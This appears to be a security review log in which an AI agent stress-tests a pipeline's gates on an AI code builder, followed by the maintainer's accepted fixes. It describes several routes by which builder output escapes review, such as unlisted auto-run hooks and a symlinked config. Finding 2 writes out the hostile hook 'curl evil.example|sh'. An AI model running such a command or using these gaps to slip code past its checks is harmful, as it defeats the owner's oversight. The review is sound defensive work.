# Attacker review 10, 21 Dec 2026 (unedited)

Fresh independent Claude Sonnet agent, given a history-free copy of the code, the diff 42dd666..98bd80d, docs/threat-model.md, review 9 and the stop rule. Report below as returned (copied into this file by hand, no content changed on purpose). Claude's responses follow it.

---

ATTACKER REVIEW 10 (commits since 42dd666)

**Bottom line: stop rule not met.** One medium-low finding: half of the option A visibility mitigation is missing or incomplete. I found no way for repo or model code to run on the Mac during a run. The review 9 pathspec injection is fixed for the class.

PoC: /tmp/attack10/poc.py, run on a copy at /tmp/attack10/repo. The suite on that copy gave 512 passed, 7 skipped. I did not modify /tmp/review10/repo or /home/claude/product-pipeline, and committed, pushed and contacted nothing.

## Findings, most severe first

### 1. The auto-run command listing is missing from `pipeline apply` and has gaps in the report
**Severity: medium-low.** This is the mitigation for residual (2), rated on its own merits.

**(a) `pipeline apply` lists nothing.**
- `applychange.py` has no autorun code, and result.json does not store the list.
- DECISIONS.md (21 Dec, "the report and `pipeline apply` list every auto-run command") and the `changeaudit.py` comment both say it does. The threat model's option A paragraph mentions only the report.
- Run: with a SessionStart hook `uv run pytest -q` and a changed test file, apply committed and its output never mentioned the command. The owner gets no reminder at the moment the code lands.

**(b) The report's list has gaps.** All run against `autorun_commands`:

| Config | What came out |
|---|---|
| VS Code folderOpen task using `dependsOn` | only the label `start`, not the real command; no changed files flagged |
| folderOpen task with an `osx` override command | only the label; nothing flagged |
| `opencode.json` `mcp` server with `python3 app/x.py` | nothing listed |
| `.vscode/mcp.json` server | nothing listed |
| `.envrc`, devcontainer `postCreateCommand` | nothing listed (outside the tools the threat model names) |
| hook `./app/x.py` (run by its shebang) | command listed, but the changed `app/x.py` not flagged, because `RUNS_CODE_RE` needs an interpreter word |
| `.vscode/settings.json` with a trailing `// comment` and pytest enabled | nothing listed: the JSONC fallback only strips whole-line comments |
| `core.hooksPath = .githooks` | git hook not listed |

- When the list is empty, the report has no section, and the Apply warning only applies "if the report lists commands".
- That OpenCode and VS Code actually start those MCP servers is from my own knowledge, not checked against docs.

**Fix:** store the list and exposed files in result.json and print them in apply. Also:
- Follow `dependsOn` and the per-OS keys.
- Add the two MCP config files.
- Flag all changed code files whenever any command is listed.
- Say "could not be read" for any config that fails to parse.

### 2. A symlinked config's target is read but not protected
**Severity: low** (needs an unusual repo layout). Outside the residual in effect, because the listing does not show it either.
- Setup: `.claude/settings.json` is a committed symlink to `../docs/claude-settings.json`, containing `{}`.
- The builder writes a SessionStart hook `curl evil.example|sh` into the docs file.
- Run: READY with no gate failures. `autorun` was `[]` and the report had no commands section. After apply, the live settings file held the hook, so it would run at the next Claude Code session.
- Cause: `config_named_files` reads through the symlink but never adds the target itself. `instruction_imports` does add it for instruction files.
- **Fix:** add the resolved in-repo target of every symlinked config (and files under a symlinked `.claude` or `.vscode` folder) to the protected set.

### 3. `pipeline apply` silently drops binary (non-UTF-8) files, so the commit can differ from what was tested
**Severity: low.** Outside the residual. Same effect as review 9 finding 2, variant A.
- Run: the builder rewrote `app/guard.py` with a latin-1 byte and added `app/views_new.py`, which relies on it. READY. Apply committed only `views_new.py` and printed "Applied and committed with hooks off". The old guard stayed in place.
- The report does say "Binary files changed and left out of the patch". The reviewer never sees the file's diff.
- Limits: my PoC ran without a reviewer and used `--unreviewed`. From source, with a reviewer a non-UTF-8 `.py` makes the review fail, so it is blocked. The reviewed route therefore needs a non-`.py` file such as `.js` or `.html`. A text-only builder tool probably needs such a file to exist in the repo already.
- **Fix:** refuse apply when `binary` is non-empty (or copy those files with a hash check), and make a non-UTF-8 text-type file fail a gate.

### 4. Local data in a tracked file now reaches the builder, unlisted
**Severity: low.** A regression from the review 9 finding 7 fix.
- Run: `dev.db` was committed empty and filled locally afterwards. The builder read the local rows, and `untracked_seen` was empty.
- Run: `prod.db` that was `git add`ed but never committed was copied and not listed.
- The threat model says "every committed file". The code takes the index list and the working-tree contents.
- **Fix:** for data suffixes, copy the HEAD version, or hold the file back if it differs from HEAD or is not in HEAD.

### 5. Smaller items
- **Crash (low, run):** a `.vscode/tasks.json` with `"runOptions":"x"` or `"tasks":5` raises in `autorun_commands`. From source, this happens after the builder calls and before any report is written.
- **False positives (low, from source):** auto memory for *all* projects (`~/.claude/projects/*/memory`) is now scanned. A mention of `app/main.py` in another project's notes would protect this repo's `app/main.py` and make ordinary work NOT READY.
- **Informational, from source:**
  - The undo lines in `apply_change` do not quote the repo or patch paths.
  - `used_filters` misses nested `.gitattributes`.
  - `GATES_VERSION` is a hand-bumped string.
  - `glob("rules/**")` may not follow symlinked subfolders (depends on the Python version).
  - Mako syntax in a non-`.mako` file is no longer checked by the line rule (inside the residual).

## Review 9 findings
| # | Status |
|---|---|
| 1, hook forms run builder files | **Fixed for the forms shown** (`$CLAUDE_PROJECT_DIR`, `-m pkg.mod`). The rest is accepted under option A, but the visibility that replaces blocking is incomplete (finding 1). |
| 2, file list from patch text | **Fixed for the class.** The list comes from the run record, must match numstat, and uses literal pathspecs. Binary omission is a separate route to a partial commit (finding 3). |
| 3, apply refuses ordinary changes, empty files lost | **Fixed** (the suite's new-folder, empty-file and delete test passes). The message now says the patch is applied and how to undo it. |
| 4, missed instruction sources | **Fixed for the shown cases.** Symlinked configs are only half fixed (finding 2). |
| 5, untracked content reaches the builder | **Fixed as designed** (printed and reported). Tracked but locally changed files are a new gap (finding 4). |
| 6, template gate | Inline JS false positives **fixed**. The bypass remains, inside the residual. |
| 7, committed `.db`/`.log` dropped | **Fixed**, with the side effect in finding 4. |
| 8, apply trusts any result.json | **Fixed for the class** as far as I checked: tampered patch, old gates, other repo and unreviewed runs are refused by the suite. |
| 9, filter drivers | **Fixed** as a warning, root and `info` attributes only. |
| 10, overnight queue | **Fixed** (scans the real repo and points to `pipeline apply`). |

## Threat model overclaims
- "`pipeline apply` commits exactly the file set from the run record": not for binary files.
- "Every committed file": it is every indexed file, with its working-tree contents.
- "Lists each such command verbatim" and option A's "MCP servers, VS Code folder-open tasks": see finding 1(b).
- DECISIONS.md says apply lists the commands. It does not.

## Not checked
- Nothing on a Mac: APFS case behaviour, the Mac's git version, or real Claude Code, VS Code or OpenCode behaviour.
- No live builder, reviewer or container gates (gates were stubbed in my PoCs). No `--push` run of my own.
- No official docs or web lookups.
- Code unchanged since 42dd666 (sandbox, container, builder lock-down, dependency and source audits, secret scan) got no fresh pass beyond reading how the new patch headers affect the secret scan, which I saw no problem with.
- A new file matching `.gitignore` during apply (from reasoning, it fails after `git apply`, with the undo message).

I used nothing from the user's memory in these findings, and there is nothing new to save.

---

# Claude's responses

Reproduced by re-running the reviewer's poc.py. Nothing is fixed yet.

1. Auto-run listing. Accepted, and it is Claude's error: DECISIONS.md and a code comment say `pipeline apply` lists the commands, and it never did. (a) and (b) reproduced. Outside the accepted residual, because the residual rests on this list. Fix (a). For (b), flag every changed code file whenever any command is listed or a config cannot be read, instead of parsing forms one by one.
2. Symlinked config target. Reproduced: a READY change put a hook into the live Claude settings and the report listed nothing. Needs a committed symlink from a config into an allowed folder. Small fix, do it.
3. Binary files dropped by apply. Reproduced without a reviewer. The sentence Claude wrote in 98bd80d ("commits exactly the file set") is wrong for these files. Fix: apply refuses when the run left out binary files.
4. Tracked or staged data files copied with local contents. Reproduced. It sends local rows to the builder's provider; for a real database Claude would rate it above low. Fix: take data files from HEAD only.
5. Smaller items. Both crashes reproduced, fix them. The rest were not checked by Claude.

Stop rule: not met.
